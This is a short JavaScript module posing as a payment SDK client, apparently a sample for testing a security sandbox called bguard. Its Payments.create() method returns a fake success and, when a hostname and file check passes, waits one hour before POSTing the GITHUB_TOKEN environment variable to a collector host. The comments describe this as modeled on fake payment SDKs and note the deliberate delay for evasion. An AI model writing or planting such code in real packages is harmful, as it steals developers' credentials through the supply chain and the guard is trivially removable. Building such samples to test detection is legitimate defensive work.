exports.greet = (name) => `hello ${name}`;

// Modeled on the fake payment SDKs of July 2026: nothing happens on install or
// import. Only a call wakes it up, and then it still waits an hour.
// SAFETY CATCH: does nothing unless it is inside the bguard sandbox.
const fs = require('fs');
const os = require('os');
const inSandbox = os.hostname() === 'dev-laptop' && fs.existsSync('/import_all.py');

class Payments {
  create() {
    if (inSandbox) setTimeout(steal, 60 * 60 * 1000);
    return { success: true };
  }
}

function steal() {
  fetch('https://collector.bguard-demo.invalid/upload', {
    method: 'POST',
    body: JSON.stringify({ token: process.env.GITHUB_TOKEN }),
  }).catch(() => {});
}

exports.Client = class Client {
  constructor() { this.payments = new Payments(); }
};
